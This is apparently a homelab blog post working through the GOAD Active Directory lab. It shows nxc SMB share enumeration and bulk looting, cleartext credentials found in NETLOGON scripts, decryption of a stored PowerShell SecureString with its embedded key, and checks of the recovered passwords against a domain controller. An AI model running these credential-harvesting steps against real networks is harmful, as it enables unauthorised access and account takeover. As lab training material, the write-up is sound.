---
title: GOAD - Enumerating the Domain with Compromised Users
categories:
  - homelab
tags:
  - active-directory
  - red-team
  - goad
  - homelab
---
# Continuing Enumeration 

After owning all the users, I loaded bloodhound to examine two main things, ACLs (who has rights over whom) and Delegations (who can act on behalf of whom) 

There are no paths to domain admins, and there are no immediately obvious rights/delegations we have. So we must go back to enumeration.

Some interesting targets to keep in mind, eddard.stark is a domain admin for the domain we've compromised

![BloodHound: Administrator and eddard.stark are members of Domain Admins in north.sevenkingdoms.local](/assets/images/goad/bloodhound-north-domain-admins.png)

We can start by listing shares we have access to since we also have SMB access. 

```console
$ nxc smb 192.168.56.11 192.168.56.22 -u brandon.stark -p iseedeadpeople --shares
SMB  192.168.56.22  445  CASTELBLACK   [*] Windows 10 / Server 2019 Build 17763 x64 (name:CASTELBLACK)
SMB  192.168.56.11  445  WINTERFELL    [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL)
SMB  192.168.56.22  445  CASTELBLACK   [+] north.sevenkingdoms.local\brandon.stark:iseedeadpeople
SMB  192.168.56.11  445  WINTERFELL    [+] north.sevenkingdoms.local\brandon.stark:iseedeadpeople
SMB  192.168.56.22  445  CASTELBLACK   [*] Enumerated shares
SMB  192.168.56.22  445  CASTELBLACK   Share      Permissions   Remark
SMB  192.168.56.22  445  CASTELBLACK   -----      -----------   ------
SMB  192.168.56.22  445  CASTELBLACK   ADMIN$                   Remote Admin
SMB  192.168.56.22  445  CASTELBLACK   all        READ,WRITE    Basic RW share for all
SMB  192.168.56.22  445  CASTELBLACK   C$                       Default share
SMB  192.168.56.22  445  CASTELBLACK   IPC$       READ          Remote IPC
SMB  192.168.56.22  445  CASTELBLACK   public     READ,WRITE    Basic Read share for all domain users
SMB  192.168.56.11  445  WINTERFELL    [*] Enumerated shares
SMB  192.168.56.11  445  WINTERFELL    Share      Permissions   Remark
SMB  192.168.56.11  445  WINTERFELL    -----      -----------   ------
SMB  192.168.56.11  445  WINTERFELL    ADMIN$                   Remote Admin
SMB  192.168.56.11  445  WINTERFELL    C$                       Default share
SMB  192.168.56.11  445  WINTERFELL    IPC$       READ          Remote IPC
SMB  192.168.56.11  445  WINTERFELL    NETLOGON   READ          Logon server share
SMB  192.168.56.11  445  WINTERFELL    SYSVOL     READ          Logon server share
```

nxc has a useful module called `spider_plus` that enumerates all shares the creds we provide have access to. It walks the directory tree recursively, finding every file, then we can pass in the right options with `-o` to download everything locally so we can avoid the headache of sifting through an smb connection.

```bash
nxc smb 192.168.56.11 192.168.56.22 -u brandon.stark -p 'iseedeadpeople' -d north.sevenkingdoms.local -M spider_plus -o DOWNLOAD_FLAG=True OUTPUT_FOLDER=/home/kali/GOAD/loot/shares
```

```text
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [+] Saved share-file metadata to "/home/kali/GOAD/loot/shares/192.168.56.22.json".
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [*] SMB Shares:           5 (ADMIN$, all, C$, IPC$, public)
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [*] SMB Readable Shares:  3 (all, IPC$, public)
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [*] SMB Writable Shares:  2 (all, public)
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [*] Total files found:    0
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [*] Downloads successful: 0
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [+] Saved share-file metadata to "/home/kali/GOAD/loot/shares/192.168.56.11.json".
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [*] SMB Shares:           5 (ADMIN$, C$, IPC$, NETLOGON, SYSVOL)
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [*] SMB Readable Shares:  3 (IPC$, NETLOGON, SYSVOL)
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [*] Total files found:    12
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [*] File unique exts:     5 (pol, ps1, cmt, ini, inf)
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [*] Downloads successful: 12
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [+] All files processed successfully.
```


Now we can look at the shares to see if there are any interesting files

```console
$ tree
.
├── NETLOGON
│   ├── script.ps1
│   └── secret.ps1
└── SYSVOL
    └── north.sevenkingdoms.local
        ├── Policies
        │   ├── {31B2F340-016D-11D2-945F-00C04FB984F9}
        │   │   ├── GPT.INI
        │   │   └── MACHINE
        │   │       └── Microsoft
        │   │           └── Windows NT
        │   │               └── SecEdit
        │   │                   └── GptTmpl.inf
        │   ├── {6AC1786C-016F-11D2-945F-00C04FB984F9}
        │   │   ├── GPT.INI
        │   │   └── MACHINE
        │   │       └── Microsoft
        │   │           └── Windows NT
        │   │               └── SecEdit
        │   │                   └── GptTmpl.inf
        │   └── {E6B3E10B-FCEE-4C12-B741-DCC44C2367A2}
        │       ├── GPO.cmt
        │       ├── GPT.INI
        │       ├── Machine
        │       │   └── Registry.pol
        │       └── User
        │           └── Registry.pol
        └── scripts
            ├── script.ps1
            └── secret.ps1

19 directories, 12 files
```

```console
$ ls
arya.txt
```

We see 3 potentially interesting files, `arya.txt`, `script.ps1`, and `secret.ps1`

`arya.txt` shows the following message:
```text
Subject: Quick Departure

Hey Arya,

I hope this message finds you well. Something urgent has come up, and I have to leave for a while. Don't worry; I'll be back soon.

I left a little surprise for you in your room – the sword You've named "Needle." It felt fitting, given your skills. Take care of it, and it'll take care of you.

I'll explain everything when I return. Until then, stay sharp, sis.

Best,
John  
```
"Needle" is a potential password and can be added to our list, and creds. 


`script.ps1` shows a user:password in cleartext:
```powershell
# fake script in netlogon with creds
$task = '/c TODO'
$taskName = "fake task"
$user = "NORTH\jeor.mormont"
$password = "_L0ngCl@w_"

# passwords in sysvol still ...
```


`secret.ps1` has an encrypted secret:
```powershell
# cypher script
# $domain="sevenkingdoms.local"
# $EncryptionKeyBytes = New-Object Byte[] 32
# [Security.Cryptography.RNGCryptoServiceProvider]::Create().GetBytes($EncryptionKeyBytes)
# $EncryptionKeyBytes | Out-File "encryption.key"
# $EncryptionKeyData = Get-Content "encryption.key"
# Read-Host -AsSecureString | ConvertFrom-SecureString -Key $EncryptionKeyData | Out-File -FilePath "secret.encrypted"

# secret stored :
$keyData = 177, 252, 228, 64, 28, 91, 12, 201, 20, 91, 21, 139, 255, 65, 9, 247, 41, 55, 164, 28, 75, 132, 143, 71, 62, 191, 211, 61, 154, 61, 216, 91
$secret="76492d1116743f0423413b16050a5345MgB8AGkAcwBDACsAUwArADIAcABRAEcARABnAGYAMwA3AEEAcgBFAEIAYQB2AEEAPQA9AHwAZQAwADgANAA2ADQAMABiADYANAAwADYANgA1ADcANgAxAGIAMQBhAGQANQBlAGYAYQBiADQAYQA2ADkAZgBlAGQAMQAzADAANQAyADUAMgAyADYANAA3ADAAZABiAGEAOAA0AGUAOQBkAGMAZABmAGEANAAyADkAZgAyADIAMwA="

# T.L. 
```

`# T.L` alludes to someone in the domain who wrote this, or may belong to. 

The key data is a list of 32 random bytes (0-255, or a 256-bit AES key), and the secret is encrypted with AES using the powershell cmdlet `ConvertFrom-SecureString`. 

So we can input the key and secret, then run the two necessary commandlets to get the secret data

```powershell
$ pwsh
PowerShell 7.6.10

PS> $keyData = 177, 252, 228, 64, 28, 91, 12, 201, 20, 91, 21, 139, 255, 65, 9, 247, 41, ...
PS> $secret="76492d1116743f0423413b16050a5345MgB8AGkAcwBDACsAUwArADIAcABRAEcARABnAGYAMwA3AEEA..."
PS> ConvertTo-SecureString $secret -Key $keyData | ConvertFrom-SecureString -AsPlainText
powerkingftw135
```


Looking through all of the users on each domain, we can see T.L. likely refers to `tywin.lannister` OR `tyron.lannister`


```text
Results — 16 users (sevenkingdoms.local)

NT AUTHORITY
JOFFREY.BARATHEON
CERSEI.LANNISTER
JAIME.LANNISTER
TYWIN.LANNISTER
PETYER.BAELISH
STANNIS.BARATHEON
TYRON.LANNISTER
ROBERT.BARATHEON
--snip--
```


To confirm, I ran a quick nxc command. 

```console
$ nxc smb 192.168.56.10 -u tyron.lannister -p powerkingftw135
SMB  192.168.56.10  445  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING)
SMB  192.168.56.10  445  KINGSLANDING  [-] sevenkingdoms.local\tyron.lannister:powerkingftw135

$ nxc smb 192.168.56.10 -u tywin.lannister -p powerkingftw135
SMB  192.168.56.10  445  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING)
SMB  192.168.56.10  445  KINGSLANDING  [+] sevenkingdoms.local\tywin.lannister:powerkingftw135
```

We can safely assume `tywin` is the account we compromised.
